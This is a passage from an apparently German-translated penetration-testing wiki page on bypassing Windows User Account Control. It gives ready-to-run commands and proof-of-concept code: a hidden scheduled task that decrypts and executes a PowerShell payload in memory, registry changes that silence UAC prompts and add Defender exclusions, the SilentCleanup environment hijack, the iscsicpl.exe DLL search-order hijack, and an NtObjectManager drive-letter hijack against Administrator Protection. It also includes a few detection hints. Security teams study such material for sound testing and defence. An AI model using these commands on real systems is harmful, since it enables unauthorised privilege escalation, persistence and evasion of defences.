Nach der Rechteerhöhung **deaktiviert Malware häufig künftige Abfragen** , indem sie `HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\ConsentPromptBehaviorAdmin` auf `0` setzt. Anschließend führt sie weitere Maßnahmen zur Abwehrumgehung aus (z. B. `Add-MpPreference -ExclusionPath C:\ProgramData`) und richtet die Persistenz erneut ein, um mit hoher Integritätsstufe ausgeführt zu werden. Eine typische Persistenzaufgabe speichert ein **XOR-verschlüsseltes PowerShell-Skript** auf dem Datenträger und entschlüsselt und führt es stündlich im Arbeitsspeicher aus:<sup>[[5]](#references)</sup>

```powershell
schtasks /create /sc hourly /tn "OneDrive Startup Task" /rl highest /tr "cmd /c powershell -w hidden $d=[IO.File]::ReadAllBytes('C:\ProgramData\VljE\zVJs.ps1');$k=[Text.Encoding]::UTF8.GetBytes('Q');for($i=0;$i -lt $d.Length;$i++){$d[$i]=$d[$i]-bxor$k[$i%$k.Length]};iex ([Text.Encoding]::UTF8.GetString($d))"
```

Auch bei dieser Variante wird der Dropper entfernt und es bleiben nur die abgelegten Payloads zurück. Zur Erkennung muss daher die Überwachung des **`CurVer`-Hijackings**, der Manipulation von `ConsentPromptBehaviorAdmin`, des Anlegens von Defender-Ausnahmen oder von geplanten Aufgaben erfolgen, die PowerShell im Arbeitsspeicher entschlüsseln.<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="uac-bypass-via-silentcleanup-task-hkcuenvironmentwindir"></span>UAC-Umgehung über die Aufgabe `SilentCleanup` (`HKCU\Environment\windir`)

`SilentCleanup` startet `cleanmgr.exe` mit höchsten Rechten und löst `%windir%` anhand der Benutzerumgebung auf. Wenn Sie `HKCU\Environment\windir` kontrollieren, können Sie diese Auflösung auf einen beliebigen Befehl umleiten und ohne Zustimmungsdialog eine hohe Integritätsstufe erreichen.<sup>[[8]](#references)</sup> Diese Methode sollte auch auf aktuellen Builds noch getestet werden, da UACME die Technik weiterhin aufführt und aktuelle Fehlerberichte darauf hindeuten, dass unter Windows 11 24H2 möglicherweise nur geringfügige Anpassungen an der Quotierung erforderlich sind.<sup>[[3]](#references)</sup>

```cmd
reg add "HKCU\Environment" /v windir /d "cmd.exe /c start powershell.exe" /f
schtasks /Run /TN "\Microsoft\Windows\DiskCleanup\SilentCleanup"
reg delete "HKCU\Environment" /v windir /f
```

Wenn die Aufgabe den Pfad in diesem Build in Anführungszeichen setzt, versuchen Sie es erneut mit einer Payload, die mit einem Anführungszeichen endet (z. B. `cmd.exe"`). Entfernen Sie nach dem Testen stets `HKCU\Environment\windir`.

#### <span class="translation-source-anchor" id="more-uac-bypass"></span>Weitere UAC-Umgehungsmethoden

Viele klassische UAC-Umgehungen, die UI-Abläufe, COM-Objekte oder Desktop-Interaktionen ausnutzen, erfordern eine **vollständig interaktive Sitzung** mit dem Opfer; eine gewöhnliche `nc.exe`-Shell oder ein Dienst, der in **Sitzung 0** läuft, reicht oft nicht aus.

Das lässt sich oft mit einer **Meterpreter** -Sitzung lösen. Migrieren Sie zu einem **Prozess** , dessen Wert für **Session** **1** ist:

![ms-settings auf eine benutzerdefinierte Erweiterung (.thm) verweisen lassen und diese Erweiterung unserem Payload zuordnen – weitere UAC-Umgehung: Das lässt sich mit einer Meterpreter-Sitzung erreichen. Migrieren Sie zu einem Prozess, dessen Session-Wert …](<../../images/image (863).png>)

(_explorer.exe_ sollte funktionieren)

### <span class="translation-source-anchor" id="uac-bypass-with-gui"></span>UAC-Umgehung mit GUI

Wenn Sie Zugriff auf eine **GUI haben, können Sie die UAC-Abfrage einfach bestätigen** , sobald sie erscheint; eine technische Umgehung ist nicht wirklich erforderlich. Daher reicht eine GUI-Sitzung oft aus, um die praktischen Hürden zu umgehen, die UAC mit sich bringt.

Wenn Sie außerdem eine GUI-Sitzung übernehmen, die jemand verwendet hat (möglicherweise über RDP), gibt es **einige Tools, die als Administrator ausgeführt werden** , über die Sie beispielsweise direkt **eine** **cmd** **als Administrator ausführen** können ohne erneut von UAC dazu aufgefordert zu werden, etwa mit [**https://github.com/oski02/UAC-GUI-Bypass-appverif**](https://github.com/oski02/UAC-GUI-Bypass-appverif). Das könnte etwas **unauffälliger** sein.

### <span class="translation-source-anchor" id="noisy-brute-force-uac-bypass"></span>Lauter UAC-Umgehungsversuch per Brute Force

Wenn Lärm kein Problem ist, kann ein Tool wie [**ForceAdmin**](https://github.com/Chainski/ForceAdmin) wiederholt eine Erhöhung der Berechtigungen anfordern, bis der Benutzer sie akzeptiert.

### <span class="translation-source-anchor" id="your-own-bypass---basic-uac-bypass-methodology"></span>Eigene Umgehung – grundlegende UAC-Umgehungsmethodik

Wenn Sie sich **UACME** ansehen, werden Sie feststellen, dass **viele UAC-Umgehungen DLL-Hijacking ausnutzen** (häufig indem eine Anwendung mit erhöhten Rechten eine vom Angreifer kontrollierte DLL aus einem beschreibbaren Pfad lädt). [Lesen Sie hier, wie Sie eine DLL-Hijacking-Sicherheitslücke finden](../windows-local-privilege-escalation/dll-hijacking/index.html).

1. Finden Sie eine Binärdatei, die sich **automatisch mit erhöhten Rechten ausführen lässt** (prüfen Sie, ob sie beim Ausführen mit hoher Integritätsstufe läuft).
2. Suchen Sie mit Procmon nach Ereignissen vom Typ „**NAME NOT FOUND**“, die für **DLL-Hijacking** anfällig sein könnten.
3. Sie müssen die DLL wahrscheinlich in einige **geschützte Pfade** (z. B. C:\Windows\System32), für die Sie keine Schreibberechtigung haben, **schreiben** . Dies können Sie folgendermaßen umgehen:
   1. **wusa.exe**: Windows 7, 8 und 8.1. Damit lässt sich der Inhalt einer CAB-Datei in geschützte Pfade entpacken (da dieses Tool mit hoher Integritätsstufe ausgeführt wird).
   2. **IFileOperation**: Windows 10.
4. Erstellen Sie ein **Skript** , das Ihre DLL in den geschützten Pfad kopiert und die anfällige, automatisch mit erhöhten Rechten ausgeführte Binärdatei startet.

### <span class="translation-source-anchor" id="another-uac-bypass-technique"></span>Eine weitere Technik zur UAC-Umgehung

Es wird überwacht, ob eine **automatisch mit erhöhten Rechten gestartete Binärdatei** versucht, aus der **Registrierung** den **Namen/Pfad** einer **Binärdatei** oder eines **Befehls** zur **Ausführung** zu **lesen** (dies ist besonders interessant, wenn die Binärdatei diese Informationen in **HKCU** sucht).

### <span class="translation-source-anchor" id="uac-bypass-via-syswow64iscsicplexe--user-path-dll-hijack"></span>UAC-Umgehung über `SysWOW64\iscsicpl.exe` und DLL-Hijacking über den benutzerspezifischen `PATH`

Die 32-Bit-Datei `C:\Windows\SysWOW64\iscsicpl.exe` ist eine **automatisch mit erhöhten Rechten gestartete** Binärdatei, die sich ausnutzen lässt, um `iscsiexe.dll` anhand der Suchreihenfolge zu laden. Wenn Sie eine schädliche `iscsiexe.dll` in einem **vom Benutzer beschreibbaren** Ordner ablegen und anschließend den `PATH` des aktuellen Benutzers ändern können (beispielsweise über `HKCU\Environment\Path`), sodass dieser Ordner durchsucht wird, kann Windows die Angreifer-DLL in den Prozess der erhöhten `iscsicpl.exe` laden, **ohne eine UAC-Abfrage anzuzeigen**.<sup>[[1]](#references)[[6]](#references)</sup>

Praktische Hinweise:
- Dies ist nützlich, wenn der aktuelle Benutzer Mitglied der Gruppe **Administratoren** ist, aufgrund der Benutzerkontensteuerung (UAC) aber mit **mittlerer Integrität** ausgeführt wird.
- Für diesen Bypass ist die Kopie in **SysWOW64** relevant. Behandle die Kopie in **System32** als separate Binärdatei und überprüfe ihr Verhalten unabhängig.
- Die Methode kombiniert **automatische Erhöhung** mit einer **Hijacking-Attacke auf die DLL-Suchreihenfolge**. Daher eignet sich derselbe ProcMon-Workflow wie bei anderen UAC-Bypässen, um das Laden der fehlenden DLL zu überprüfen.

Minimaler Ablauf:

```cmd
copy iscsiexe.dll %TEMP%\iscsiexe.dll
reg add "HKCU\Environment" /v Path /t REG_SZ /d "%TEMP%" /f
C:\Windows\System32\cmd.exe /c C:\Windows\SysWOW64\iscsicpl.exe
```

Ansätze zur Erkennung:
- Löse einen Alarm aus, wenn auf `reg add` bzw. Schreibvorgänge in der Registrierung unter `HKCU\Environment\Path` unmittelbar die Ausführung von `C:\Windows\SysWOW64\iscsicpl.exe` folgt.
- Suche nach `iscsiexe.dll` an **benutzergesteuerten** Speicherorten wie `%TEMP%` oder `%LOCALAPPDATA%\Microsoft\WindowsApps`.
- Setze Starts von `iscsicpl.exe` mit unerwarteten untergeordneten Prozessen oder DLL-Ladevorgängen außerhalb der üblichen Windows-Verzeichnisse in Beziehung.

### <span class="translation-source-anchor" id="newer-research-worth-checking-separately"></span>Neuere Forschung, die separat überprüft werden sollte

Einige Angriffsketten aus der Zeit nach 2024 ähneln nicht mehr den klassischen Hijacking-Angriffen auf Registrierungsschlüssel unter `HKCU\Software\Classes`. So können etwa durch eine Vergiftung des Aktivierungskontext-Caches eine **Neuzuordnung von Laufwerken** und eine **DLL-Umleitung** verkettet werden, um über vertrauenswürdige Benutzeroberflächen bzw. automatisch erhöhte Binärdateien wie `ctfmon.exe` und spätere Ziele wie `fodhelper.exe` von mittlerer zu hoher Integrität zu gelangen. Anstatt das umfangreiche PoC hier zu duplizieren, sieh dir die kompakten Payload-Beispiele hier an:

{{#ref}}
../windows-local-privilege-escalation/windows-c-payloads.md
{{#endref}}

### <span class="translation-source-anchor" id="administrator-protection-preview-drive-letter-hijack-via-per-logon-session-dos-device-map"></span>Administrator Protection (Vorschau): Hijacking von Laufwerksbuchstaben über die DOS-Gerätezuordnung pro Anmeldesitzung

> [!NOTE]
> Stand August 2026 dokumentiert Microsoft Administrator Protection weiterhin als **Insider-Vorschau**: Die Einführung im Oktober 2025 wurde zurückgenommen und ist für einen späteren Zeitpunkt geplant. Vergewissere dich vor dem Testen dieser Angriffsketten, dass **der Admin-Genehmigungsmodus mit Administrator Protection** tatsächlich aktiviert und das Gerät neu gestartet wurde; eine unveränderte Versionsangabe 25H2 allein beweist nicht, dass die Funktion aktiv ist.<sup>[[10]](#references)</sup>

Die vollständige Angriffsfläche von `RAiLaunchAdminProcess` / UIAccess auf Windows-11-25H2-Vorschaubuilds findest du auf der entsprechenden Seite:

{{#ref}}
../windows-local-privilege-escalation/uiaccess-admin-protection-bypass.md
{{#endref}}

Windows 11 25H2 „Administrator Protection“ verwendet Shadow-Admin-Tokens mit sitzungsspezifischen `\Sessions\0\DosDevices/<LUID>`-Zuordnungen. Das Verzeichnis wird beim ersten Auflösen von `\??` verzögert durch `SeGetTokenDeviceMap` erstellt. Wenn der Angreifer das Shadow-Admin-Token nur mit **SecurityIdentification** imitiert, wird das Verzeichnis mit dem Angreifer als **Eigentümer** erstellt (übernimmt `CREATOR OWNER`), sodass Laufwerksbuchstabenverknüpfungen Vorrang vor `\GLOBAL??` haben.<sup>[[7]](#references)</sup>

**Schritte:**

1. Rufe in einer Sitzung mit geringen Berechtigungen `RAiProcessRunOnce` auf, um eine Shadow-Admin-Instanz von `runonce.exe` ohne Eingabeaufforderung zu starten.
2. Dupliziere das primäre Token in ein Token mit **Identifikation** und imitiere es, während du `\??` öffnest, um die Erstellung von `\Sessions\0\DosDevices/<LUID>` unter der Kontrolle des Angreifers zu erzwingen.
3. Erstelle dort einen `C:`-Symlink, der auf vom Angreifer kontrollierten Speicher verweist. Nachfolgende Dateisystemzugriffe in dieser Sitzung lösen `C:` zum Angreiferpfad auf und ermöglichen so ein DLL-/Datei-Hijacking ohne Eingabeaufforderung.

**PowerShell-PoC (NtObjectManager):**
```powershell
$pid = Invoke-RAiProcessRunOnce
$p = Get-Process -Id $pid
$t = Get-NtToken -Process $p
$id = New-NtTokenDuplicate -Token $t -ImpersonationLevel Identification
Invoke-NtToken $id -ImpersonationLevel Identification { Get-NtDirectory "\??" | Out-Null }
$auth = Get-NtTokenId -Authentication -Token $id
New-NtSymbolicLink "\Sessions\0\DosDevices/$auth/C:" "\??\\C:\\Users\\attacker\\loot"
```

Auf Vorschauhosts protokolliert der Administratorschutz Genehmigungen und Fehler als ETW-Ereignisse **15031** und **15032** unter dem Anbieter `Microsoft-Windows-LUA`. Die Ereignisse enthalten die SID des anfordernden Benutzers, den Anwendungspfad, das Ergebnis, das verwaltete Administratorkonto und die Authentifizierungsmethode. Wiederholte Exploitversuche oder fehlgeschlagene UI-Steuerung bleiben also nicht ohne Telemetriedaten.<sup>[[10]](#references)</sup>

```cmd
logman start AdminProtectionTrace -p {93c05d69-51a3-485e-877f-1806a8731346} -ets
rem reproduce the elevation attempt
logman stop AdminProtectionTrace -ets
```



### <span class="translation-source-anchor" id="secure-desktop-input-forwarded-through-a-writable-shared-memory-ring"></span>Eingaben vom sicheren Desktop über einen beschreibbaren Ring im gemeinsam genutzten Speicher weiterleiten

Ein Hilfsprogramm für den sicheren Desktop kann die UAC-Eingabeaufforderung untergraben, wenn ein Benutzer mit mittlerer Integritätsstufe in seine Eingabe-IPC schreiben kann. Im beschriebenen Steam-Entwurf startet `IClientSecureDesktop::BStartStreaming` `secure_desktop_capture.exe` als SYSTEM auf `winsta0\winlogon`. Es stellt `Global\SecureDesktopInput_mem-IPCWrapper` mit `GENERIC_ALL`-Zugriff für Benutzer bereit; das Hilfsprogramm verarbeitet Ring-Einträge und ruft auf dem sicheren Desktop `SendInput` auf. Das unterscheidet sich von UIAccess oder einer Änderung von `PromptOnSecureDesktop`: Die Eingabe wird von einem Prozess weitergeleitet, der bereits dort ausgeführt wird. Im Abschnitt [IPC-Bootstrap des Dienstes](../windows-local-privilege-escalation/abusing-auto-updaters-and-ipc.md#shared-memory-bootstrap-into-privileged-service-ipc) wird erläutert, wie der Client diesen Handler erreicht. <sup>[[15]](#references)[[16]](#references)</sup>

Der Ring hat 128 Einträge mit jeweils 173 Byte. Sein Schreib- und Lesecounter befinden sich bei `0x414` und `0x418`, Eintrag `N` bei `0x41c + 173*N`. Setze das erste Byte des Eintrags für Klartext auf `0`, kopiere unmittelbar dahinter eine 40 Byte große Windows-`INPUT`-Struktur und erhöhe dann den Schreibcounter. Bei einem Administrator mit mittlerer Integritätsstufe, der eine Zustimmungseingabeaufforderung sieht, kann ein Tastendruck auf `Y` mit anschließendem Loslassen das zustimmende UAC-Steuerelement aktivieren, nachdem eine ausführbare Datei gestartet wurde, die eine Erhöhung der Berechtigungen anfordert; eine Anmeldeaufforderung für Standardbenutzer lässt sich damit nicht beantworten. Die **Zustimmungsschranke ist weiterhin relevant**: Das Hilfsprogramm leitet Eingaben nur weiter, nachdem der Benutzer seine `InputEnabled`-Eingabeaufforderung für den aktuellen 90-tägigen Autorisierungszeitraum bestätigt hat. Eine allein les- und beschreibbare Zuordnung beweist nicht, dass Eingaben die Eingabeaufforderung erreichen; vergleiche den Lesecounter vor und nach einem kontrollierten Test. <sup>[[15]](#references)[[16]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [LOLBAS: Iscsicpl.exe](https://lolbas-project.github.io/lolbas/Binaries/Iscsicpl/)
- [2] [Microsoft-Dokumentation – Funktionsweise der Benutzerkontensteuerung](https://learn.microsoft.com/windows/security/identity-protection/user-account-control/how-user-account-control-works)
- [3] [UACME – Sammlung von Techniken zur Umgehung der UAC](https://github.com/hfiref0x/UACME)
- [4] [WinPwnage – Kompatibilitätsscanner und Starter für die Umgehung der UAC](https://github.com/rootm0s/WinPwnage)
- [5] [Checkpoint Research – KONNI nutzt KI zur Erstellung von PowerShell-Backdoors](https://research.checkpoint.com/2026/konni-targets-developers-with-ai-malware/)
- [6] [Check Point Research – Operation TrueChaos: Zero-Day-Exploitation gegen südostasiatische Regierungsziele](https://research.checkpoint.com/2026/operation-truechaos-0-day-exploitation-against-southeast-asian-government-targets/)
- [7] [Project Zero – Umgehung des Windows-Administratorschutzes](https://projectzero.google/2026/26/windows-administrator-protection.html)
- [8] [Sigma / Detection.FYI – UAC mithilfe der SilentCleanup-Aufgabe umgehen](https://detection.fyi/sigmahq/sigma/windows/registry/registry_set/registry_set_bypass_uac_using_silentcleanup_task/)
- [9] [R41N3RZUF477 – Umgehungen von UnifiedConsent, TabTip und Narrator „Immer benachrichtigen“](https://github.com/hfiref0x/UACME/issues/173)
- [10] [Microsoft Learn – Administratorschutz](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/administrator-protection/)
- [11] [Google Project Zero – Lokale Windows-RPC-Server aus .NET aufrufen](https://projectzero.google/2019/12/calling-local-windows-rpc-servers-from.html)
- [12] [Kaspersky Securelist – HoneyMyte erweitert CoolClient um ein signiertes Windows-Kernel-Rootkit](https://securelist.com/honeymyte-coolclient-driver-rootkit/121028)
- [13] [Group-IB – KGB RAT: Ein vollständig unentdeckbarer Windows-Trojaner zum Ausspionieren, Stehlen und Terrorisieren](https://www.group-ib.com/blog/kgb-rat-windows-fud-trojan/)
- [14] [LOLBAS – ComputerDefaults.exe](https://lolbas-project.github.io/lolbas/Binaries/ComputerDefaults/)
- [15] [Atredis – Das Ventil umlegen](https://atredis.com/blog/2026/10/28/turning-the-valve)
- [16] [Atredis – PoCs zum Umlegen des Ventils](https://github.com/atredispartners/proof-of-concept/tree/main/turning-the-valve/code)
- [17] [Originaler PoC für QuickAssist-UAC-Bypass](https://github.com/R41N3RZUF477/QuickAssist_UAC_Bypass)
- [18] [Microsoft Edge WebView2-Richtlinie BrowserExecutableFolder](https://learn.microsoft.com/en-us/deployedge/microsoft-edge-webview-policies)
- [19] [Project Zero – Umgehung des Administratorschutzes durch Missbrauch des UI-Zugriffs](https://projectzero.google/2026/02/windows-administrator-protection.html)
{{#include ../../banners/hacktricks-training.md}}
